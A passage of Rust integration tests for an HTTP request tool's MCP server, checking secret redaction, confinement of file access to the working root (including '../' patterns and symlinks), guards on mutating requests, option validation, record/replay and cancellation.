            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {
                "_meta": meta,
                "name": "run_requests",
                "arguments": {"pattern": pattern, "dry_run": true}
            }
        }),
    );

    let (status, stdout_text, stderr_text) = run_mcp_session(
        &dir,
        &[("SUZI_SECRET_TOK", "inline-mcp-secret-456")],
        &input,
    );
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let list_call = &responses[&1]["result"];
    assert_eq!(list_call["isError"], false);
    let listed: Value =
        serde_json::from_str(list_call["content"][0]["text"].as_str().unwrap()).unwrap();
    let expected = serde_json::json!([{
        "file": request_file.display().to_string().replace('\\', "/"),
        "name": "ping",
        "method": "GET",
        "url": "{{base}}/ping?t=***",
        "tags": []
    }]);
    assert_eq!(list_call["structuredContent"], expected);
    assert_eq!(listed, expected);
    assert_eq!(list_call["resultType"], "complete");

    let run_call = &responses[&2]["result"];
    assert_eq!(run_call["isError"], false);
    assert_eq!(run_call["resultType"], "complete");
    let run_text: Value =
        serde_json::from_str(run_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(run_call["structuredContent"], run_text);
    assert_eq!(
        run_text["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(
        run_text["results"][0]["url"],
        "https://file.example/ping?t=***"
    );
    assert!(!stdout_text.contains("inline-mcp-secret-456"));
    assert!(!stderr_text.contains("inline-mcp-secret-456"));
}

#[test]
fn mcp_stdio_describe_requests_metadata_filters_and_root_confinement() {
    let dir = TestDir::new("mcpdescribe");
    let outside = TestDir::new("mcpdescribe-outside");
    let request_file = dir.write(
        "a.http",
        "\
@base = http://example.test
# @name login
# @tag smoke
# @assert status == 200
# @capture token = jsonpath $.token
POST {{base}}/login?token={{secret:tok}}
Authorization: Bearer {{secret:tok}}
Content-Type: application/json

{\"token\":\"{{secret:tok}}\"}

###
# @name other
GET {{base}}/other
",
    );
    dir.write(
        "other.http",
        "# @name plain\nGET http://example.test/plain\n",
    );
    outside.write(
        "outside.http",
        "GET http://outside.example/leak?m=outside-detail-marker\n",
    );
    let pattern = format!("{}/**/*.http", dir.path().display());
    let outside_pattern = format!("{}/**/*.http", outside.path().display());
    let input = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {
                "name": "describe_requests",
                "arguments": {
                    "pattern": pattern,
                    "tags": ["smoke"],
                    "request": ["login"]
                }
            }
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 2,
            "method": "tools/call",
            "params": {"name": "describe_requests", "arguments": {"pattern": outside_pattern}}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {"name": "describe_requests", "arguments": {"pattern": "["}}
        }),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {
                "name": "describe_requests",
                "arguments": {"pattern": pattern, "tags": ["nope"]}
            }
        }),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(
        &dir,
        &[("SUZI_SECRET_TOK", "raw-mcp-describe-secret-777")],
        &input,
    );
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let call = &responses[&1]["result"];
    assert_eq!(call["isError"], false);
    let described: Value =
        serde_json::from_str(call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        described,
        serde_json::json!([{
            "file": request_file.display().to_string().replace('\\', "/"),
            "index": 1,
            "name": "login",
            "method": "POST",
            "url": "{{base}}/login?token=***",
            "tags": ["smoke"],
            "headers": [
                {"name": "Authorization", "value": "Bearer ***"},
                {"name": "Content-Type", "value": "application/json"}
            ],
            "body_type": "json",
            "body_template": "{\"token\":\"***\"}",
            "required_variables": [
                {"name": "base", "secret": false},
                {"name": "tok", "secret": true}
            ],
            "provided_variables": [
                {"name": "base", "source": "file"},
                {"name": "token", "source": "capture"}
            ],
            "requires": [],
            "provides": ["token"],
            "assertions": [{"expr": "status == 200"}],
            "captures": [{"name": "token", "kind": "jsonpath", "expr": "$.token"}],
            "oauth": null,
            "auth": null,
            "graphql": null,
            "form": [],
            "download": null,
            "stream": false,
            "body_file": null,
            "timeout": null,
            "redirects": null,
            "retry": null,
            "poll": null,
            "mutating": true
        }])
    );

    let outside_call = &responses[&2]["result"];
    assert_eq!(outside_call["isError"], false);
    assert_eq!(outside_call["content"][0]["text"], "[]");
    let invalid_call = &responses[&3]["result"];
    assert_eq!(invalid_call["isError"], true);
    let filtered_call = &responses[&4]["result"];
    assert_eq!(filtered_call["isError"], false);
    assert_eq!(filtered_call["content"][0]["text"], "[]");

    let combined = format!("{stdout_text}{stderr_text}");
    assert!(
        !combined.contains("raw-mcp-describe-secret-777"),
        "raw secret leaked into MCP output"
    );
    assert!(
        !combined.contains("outside-detail-marker"),
        "outside-root request leaked into MCP output"
    );
}

#[test]
fn mcp_stdio_no_argument_defaults_preserve_behavior() {
    let dir = TestDir::new("mcpdefaults");
    let server = TestServer::start();
    dir.write(
        "one.http",
        &format!("# @name ping\nGET {}/status/200\n", server.base()),
    );
    let input = format!(
        "{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "list_requests", "arguments": {}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "run_requests", "arguments": {}}}),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let list_call = &responses[&1]["result"];
    assert_eq!(list_call["isError"], false);
    let listed: Value =
        serde_json::from_str(list_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        listed,
        serde_json::json!([{
            "file": "one.http",
            "name": "ping",
            "method": "GET",
            "url": format!("{}/status/200", server.base()),
            "tags": []
        }])
    );
    assert!(list_call.get("structuredContent").is_none());

    let run_call = &responses[&2]["result"];
    assert_eq!(run_call["isError"], false);
    let run_text: Value =
        serde_json::from_str(run_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(run_call["structuredContent"], run_text);
    assert_eq!(
        run_text["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(run_text["results"][0]["status"], 200);
    assert_eq!(server.request_count(), 1);
}

#[test]
fn mcp_stdio_filters_env_config_fail_fast_and_validation() {
    let dir = TestDir::new("mcpext");
    let server = TestServer::start();
    let base = server.base();
    let a_file = dir.write(
        "a.http",
        &format!(
            "# @name login\n# @tag smoke\nGET {base}/status/200?t={{{{secret:tok}}}}\n\
             ###\n# @name me\n# @tag other\nGET {base}/status/200\n"
        ),
    );
    let env_file = dir.write(
        "env.http",
        "# @name envping\n# @tag smoke\nGET {{base_url}}/status/200?t={{secret:tok}}\n",
    );
    dir.write(
        "suzi.toml",
        &format!("[environments.dev]\nbase_url = \"{base}\"\n"),
    );
    let ff_file = dir.write(
        "ff.http",
        &format!(
            "# @name first\n# @assert status == 200\nGET {base}/status/500\n\
             ###\n# @name second\n# @assert status == 200\nGET {base}/status/200\n"
        ),
    );
    let a_pattern = a_file.display().to_string().replace('\\', "/");
    let env_pattern = env_file.display().to_string();
    let ff_pattern = ff_file.display().to_string();
    let secrets = [("SUZI_SECRET_TOK", "mcp-ext-secret-9c2d")];
    let input = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": a_pattern, "tags": ["smoke"], "request": ["login"]}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": a_pattern, "tags": ["other"], "request": ["login"]}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": a_pattern, "request": ["me"]}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": a_pattern, "tags": "smoke"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": env_pattern, "dry_run": true, "env": "dev", "config": "suzi.toml"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": env_pattern, "dry_run": true, "env": "nope"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": env_pattern, "dry_run": true, "config": "missing.toml"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": a_pattern, "dry_run": true, "tags": ["smoke"], "fail_fast": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 9, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": a_pattern, "dry_run": true, "tags": ["nope"]}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 10, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": ff_pattern, "fail_fast": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 11, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": ff_pattern}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 12, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": a_pattern, "dry_run": true, "fail_fast": "yes"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 13, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": a_pattern, "dry_run": true}}}),
    );
    let before = server.request_count();
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &secrets, &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    let list_ok = &responses[&1]["result"];
    assert_eq!(list_ok["isError"], false);
    let listed: Value =
        serde_json::from_str(list_ok["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        listed,
        serde_json::json!([{
            "file": a_pattern,
            "name": "login",
            "method": "GET",
            "url": format!("{base}/status/200?t=***"),
            "tags": ["smoke"]
        }])
    );
    let list_none = &responses[&2]["result"];
    assert_eq!(list_none["isError"], false);
    assert_eq!(list_none["content"][0]["text"], "[]");
    let list_by_name = &responses[&3]["result"];
    assert_eq!(list_by_name["isError"], false);
    let listed_by_name: Value =
        serde_json::from_str(list_by_name["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(listed_by_name[0]["name"], "me");
    assert_eq!(listed_by_name[0]["tags"], serde_json::json!(["other"]));

    let bad_type = &responses[&4]["result"];
    assert_eq!(bad_type["isError"], true);
    assert_eq!(bad_type["structuredContent"]["error"]["code"], "usage");
    assert_eq!(
        bad_type["structuredContent"]["error"]["context"]["tool"],
        "list_requests"
    );
    assert_eq!(content_text(bad_type), bad_type["structuredContent"]);
    let bad_type_text = content_text(bad_type).to_string();
    assert!(bad_type_text.contains("\"error\""));
    assert!(!bad_type_text.contains("smoke"), "{bad_type_text}");

    let env_run = &responses[&5]["result"];
    assert_eq!(env_run["isError"], false, "{env_run}");
    let env_text: Value =
        serde_json::from_str(env_run["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(env_run["structuredContent"], env_text);
    assert_eq!(
        env_text["results"][0]["url"],
        format!("{base}/status/200?t=***")
    );

    let unknown_env = &responses[&6]["result"];
    assert_eq!(unknown_env["isError"], true);
    assert_eq!(unknown_env["structuredContent"]["error"]["code"], "config");
    assert_eq!(
        unknown_env["structuredContent"]["error"]["context"]["tool"],
        "run_requests"
    );
    assert_eq!(
        unknown_env["structuredContent"]["error"]["context"]["environment"],
        "nope"
    );
    assert_eq!(content_text(unknown_env), unknown_env["structuredContent"]);
    assert!(
        unknown_env["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("unknown environment")
    );
    let missing_config = &responses[&7]["result"];
    assert_eq!(missing_config["isError"], true);
    assert_eq!(
        missing_config["structuredContent"]["error"]["code"],
        "config"
    );
    assert_eq!(
        missing_config["structuredContent"]["error"]["context"]["tool"],
        "run_requests"
    );
    assert_eq!(
        content_text(missing_config),
        missing_config["structuredContent"]
    );
    assert!(
        missing_config["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("failed to read config")
    );

    let filtered_run = &responses[&8]["result"];
    assert_eq!(filtered_run["isError"], false, "{filtered_run}");
    let filtered_text: Value =
        serde_json::from_str(filtered_run["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        filtered_text["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert_eq!(filtered_text["results"][0]["name"], "login");
    assert_eq!(
        filtered_text["results"][0]["url"],
        format!("{base}/status/200?t=***")
    );

    let no_match = &responses[&9]["result"];
    assert_eq!(no_match["isError"], true);
    assert_eq!(no_match["structuredContent"]["error"]["code"], "no_match");
    assert_eq!(
        no_match["structuredContent"]["error"]["context"]["tool"],
        "run_requests"
    );
    assert_eq!(content_text(no_match), no_match["structuredContent"]);
    assert!(
        no_match["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("no requests match selection")
    );

    let fail_fast = &responses[&10]["result"];
    assert_eq!(fail_fast["isError"], false, "{fail_fast}");
    let fail_fast_text: Value =
        serde_json::from_str(fail_fast["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        fail_fast_text["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );
    assert_eq!(fail_fast_text["results"][0]["name"], "first");
    let continue_run = &responses[&11]["result"];
    assert_eq!(continue_run["isError"], false, "{continue_run}");
    let continue_text: Value =
        serde_json::from_str(continue_run["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        continue_text["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    assert_eq!(server.request_count() - before, 3);

    let invalid_run = &responses[&12]["result"];
    assert_eq!(invalid_run["isError"], true);
    assert_eq!(invalid_run["structuredContent"]["error"]["code"], "usage");
    assert_eq!(
        invalid_run["structuredContent"]["error"]["context"]["tool"],
        "run_requests"
    );
    assert_eq!(content_text(invalid_run), invalid_run["structuredContent"]);
    let dry_run = &responses[&13]["result"];
    assert_eq!(dry_run["isError"], false, "{dry_run}");
    let dry_text: Value =
        serde_json::from_str(dry_run["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        dry_text["results"][0]["url"],
        format!("{base}/status/200?t=***")
    );

    assert!(!stdout_text.contains("mcp-ext-secret-9c2d"));
    assert!(!stderr_text.contains("mcp-ext-secret-9c2d"));
}

#[test]
fn mcp_confines_files_guards_mutations_and_wires_run_options() {
    let dir = TestDir::new("mcphardening");
    let outside = TestDir::new("mcphardening-outside");
    let server = TestServer::start();
    let base = server.base();
    outside.write(
        "outside.http",
        "GET https://outside.example/leak?m=outside-marker-8e2a\n",
    );
    dir.write("inside.http", &format!("GET {base}/status/200\n"));
    dir.write(
        "mutate.http",
        &format!(
            "# @name mutate\nPOST {base}/redact-echo\nContent-Type: text/plain\n\nchanged-by-mcp\n"
        ),
    );
    dir.write(
        "vars.env",
        "MCP_ENV_PLAIN=from-env-mcp\nSUZI_SECRET_MCP_TOK=mcp-opt-secret-3f2a\n",
    );
    dir.write(
        "opts.http",
        &format!(
            "# @name opts\nGET {base}/redact-echo?p={{{{MCP_ENV_PLAIN}}}}&t={{{{secret:mcp_tok}}}}\n"
        ),
    );
    dir.write(
        "browser.http",
        &format!(
            "# @name browser\n# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize client_id=c\nGET {base}/oauth/browser/protected\n"
        ),
    );
    dir.write("big.http", &format!("GET {base}/big\n"));
    #[cfg(unix)]
    std::os::unix::fs::symlink(
        outside.path().join("outside.http"),
        dir.path().join("link.http"),
    )
    .unwrap();

    let outside_abs = format!("{}/**/*.http", outside.path().display());
    let outside_rel = format!(
        "{}/../{}/**/*.http",
        dir.path().display(),
        outside.path().file_name().unwrap().to_string_lossy()
    );
    let env_file = dir.path().join("vars.env").display().to_string();
    let in_root = format!("{}/**/*.http", dir.path().display());
    let mutate = format!("{}/mutate.http", dir.path().display());
    let opts = format!("{}/opts.http", dir.path().display());
    let browser = format!("{}/browser.http", dir.path().display());
    let big = format!("{}/big.http", dir.path().display());

    let messages = [
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": outside_abs}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": outside_rel}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": in_root}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": outside_abs, "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 5, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": mutate}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 6, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": mutate, "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 7, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": mutate, "allow_mutating": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 8, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": opts, "dry_run": true, "env_file": env_file, "session": "mcp-opt-session", "timeout": 5, "body_limit": "20", "oauth_login_timeout": 5}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 9, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": browser}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 10, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": browser, "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 11, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": opts, "dry_run": true, "body_limit": "lots"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 12, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": opts, "dry_run": true, "client_cert": "only.pem"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 13, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": opts, "dry_run": true, "timeout": 0}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 14, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": opts, "dry_run": true, "oauth_login_timeout": 0}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 15, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": opts, "env_file": env_file, "session": "mcp-live-session"}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 16, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": big, "body_limit": "10"}}}),
    ];
    let mut input = messages
        .iter()
        .map(ToString::to_string)
        .collect::<Vec<_>>()
        .join("\n");
    input.push('\n');
    let before = server.request_count();
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);

    for id in [1, 2] {
        let call = &responses[&id]["result"];
        assert_eq!(call["content"][0]["text"], "[]", "id {id}");
        assert!(!call.to_string().contains("outside-marker-8e2a"));
    }
    let listed = responses[&3]["result"]["content"][0]["text"]
        .as_str()
        .unwrap();
    assert!(listed.contains("inside.http"), "{listed}");
    assert!(!listed.contains("link.http"), "{listed}");
    assert!(!listed.contains("outside-marker-8e2a"), "{listed}");

    let outside_run = &responses[&4]["result"];
    assert_eq!(outside_run["isError"], true);
    assert!(
        outside_run["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("no .http files match")
    );

    let blocked = &responses[&5]["result"];
    assert_eq!(blocked["isError"], true);
    let blocked_text = blocked["content"][0]["text"].as_str().unwrap();
    assert!(
        blocked_text.contains("allow_mutating=true"),
        "{blocked_text}"
    );
    assert!(blocked_text.contains("dry_run=true"), "{blocked_text}");

    let dry = &responses[&6]["result"];
    assert_eq!(dry["isError"], false, "{dry}");
    let dry_doc: Value = serde_json::from_str(dry["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(dry_doc["results"][0]["method"], "POST");

    let mutated = &responses[&7]["result"];
    assert_eq!(mutated["isError"], false, "{mutated}");
    let mutated_doc: Value =
        serde_json::from_str(mutated["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(mutated_doc["results"][0]["method"], "POST");
    assert_eq!(mutated_doc["results"][0]["status"], 200);

    let dry_opts = &responses[&8]["result"];
    assert_eq!(dry_opts["isError"], false, "{dry_opts}");
    let dry_opts_doc: Value =
        serde_json::from_str(dry_opts["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(
        dry_opts_doc["results"][0]["url"],
        format!("{base}/redact-echo?p=from-env-mcp&t=***")
    );
    assert!(!dir.path().join(".suzi/sessions/mcp-opt-session").exists());

    let browser_blocked = &responses[&9]["result"];
    assert_eq!(browser_blocked["isError"], true);
    let browser_error = browser_blocked["content"][0]["text"].as_str().unwrap();
    assert!(
        browser_error.contains("interactive browser OAuth is disabled"),
        "{browser_error}"
    );
    assert!(
        browser_error.contains("no_browser=false"),
        "{browser_error}"
    );
    let browser_dry = &responses[&10]["result"];
    assert_eq!(browser_dry["isError"], false, "{browser_dry}");

    for (id, needle) in [
        (11, "invalid body limit"),
        (
            12,
            "--client-cert and --client-key must be provided together",
        ),
        (13, "timeout must be greater than 0 seconds"),
        (14, "oauth login timeout must be greater than 0 seconds"),
    ] {
        let call = &responses[&id]["result"];
        assert_eq!(call["isError"], true, "id {id}: {call}");
        assert!(
            call["content"][0]["text"]
                .as_str()
                .unwrap()
                .contains(needle),
            "id {id}: {call}"
        );
    }

    let live_opts = &responses[&15]["result"];
    assert_eq!(live_opts["isError"], false, "{live_opts}");
    let live_opts_doc: Value =
        serde_json::from_str(live_opts["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(live_opts_doc["results"][0]["status"], 200);
    assert!(
        dir.path()
            .join(".suzi/sessions/mcp-live-session/state.json")
            .is_file()
    );

    let big_call = &responses[&16]["result"];
    assert_eq!(big_call["isError"], false, "{big_call}");
    let big_doc: Value =
        serde_json::from_str(big_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(big_doc["results"][0]["response"]["truncated"], true);
    assert_eq!(big_doc["results"][0]["response"]["body"], "xxxxxxxxxx");

    assert_eq!(server.request_count() - before, 3);
    assert!(!stdout_text.contains("mcp-opt-secret-3f2a"));
    assert!(!stderr_text.contains("mcp-opt-secret-3f2a"));

    let fixture_dir = dir.path().join("mcp-fixtures");
    let record_file = format!("{}/big.http", dir.path().display());
    let record_input = format!(
        "{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {
                "pattern": record_file,
                "record": fixture_dir.display().to_string()
            }}
        }),
    );
    let before_record = server.request_count();
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &record_input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    assert_eq!(
        responses[&1]["result"]["isError"], false,
        "{:?}",
        responses[&1]
    );
    assert_eq!(server.request_count(), before_record + 1);
    assert!(fs::read_dir(&fixture_dir).unwrap().next().is_some());

    let replay_input = format!(
        "{}\n{}\n{}\n",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {
                "pattern": record_file,
                "replay": fixture_dir.display().to_string()
            }}
        }),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &replay_input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    let replay_call = &responses[&1]["result"];
    assert_eq!(replay_call["isError"], false, "{replay_call}");
    let replay_doc: Value =
        serde_json::from_str(replay_call["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(replay_doc["results"][0]["status"], 200);
    assert_eq!(server.request_count(), before_record + 1);
}

#[test]
fn mcp_handles_concurrent_calls_and_cancels_between_requests() {
    let dir = TestDir::new("mcpconcurrent");
    let server = TestServer::start();
    let base = server.base();
    dir.write("one.http", &format!("GET {base}/status/200\n"));
    let pattern = format!("{}/one.http", dir.path().display());
    let messages = [
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": pattern}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": pattern, "dry_run": true}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": pattern}}}),
        serde_json::json!({"jsonrpc": "2.0", "id": 4, "method": "tools/call", "params": {"name": "list_requests", "arguments": {"pattern": pattern}}}),
    ];
    let mut input = messages
        .iter()
        .map(ToString::to_string)
        .collect::<Vec<_>>()
        .join("\n");
    input.push('\n');
    let before = server.request_count();
    let (status, stdout_text, stderr_text) = run_mcp_session(&dir, &[], &input);
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    for id in [1, 2, 3, 4] {
        assert_eq!(
            responses[&id]["result"]["isError"], false,
            "id {id}: {:?}",
            responses[&id]
        );
    }
    assert_eq!(server.request_count() - before, 1);

    dir.write(
        "cancel.http",
        &format!(
            "# @name slow\nGET {base}/slow?ms=500\n###\n# @name second\nGET {base}/status/200\n"
        ),
    );
    let cancel_pattern = format!("{}/cancel.http", dir.path().display());
    let mut cmd = suzi_bin();
    cmd.current_dir(dir.path())
        .args(["mcp"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().unwrap();
    let mut stdin = child.stdin.take().unwrap();
    let mut child_stdout = child.stdout.take().unwrap();
    let mut child_stderr = child.stderr.take().unwrap();
    let (out_tx, out_rx) = mpsc::channel();
    let (err_tx, err_rx) = mpsc::channel();
    thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = child_stdout.read_to_end(&mut buf);
        let _ = out_tx.send(buf);
    });
    thread::spawn(move || {
        let mut buf = Vec::new();
        let _ = child_stderr.read_to_end(&mut buf);
        let _ = err_tx.send(buf);
    });
    for msg in [
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 0,
            "method": "initialize",
            "params": {
                "protocolVersion": "2025-06-18",
                "capabilities": {},
                "clientInfo": {"name": "integration-test", "version": "0.1.0"}
            }
        }),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
    ] {
        writeln!(stdin, "{msg}").unwrap();
    }
    stdin.flush().unwrap();
    thread::sleep(Duration::from_millis(5_200));
    let before_cancel = server.request_count();
    writeln!(
        stdin,
        "{}",
        serde_json::json!({
            "jsonrpc": "2.0",
            "id": 1,
            "method": "tools/call",
            "params": {"name": "run_requests", "arguments": {"pattern": cancel_pattern, "timeout": 5}}
        })
    )
    .unwrap();
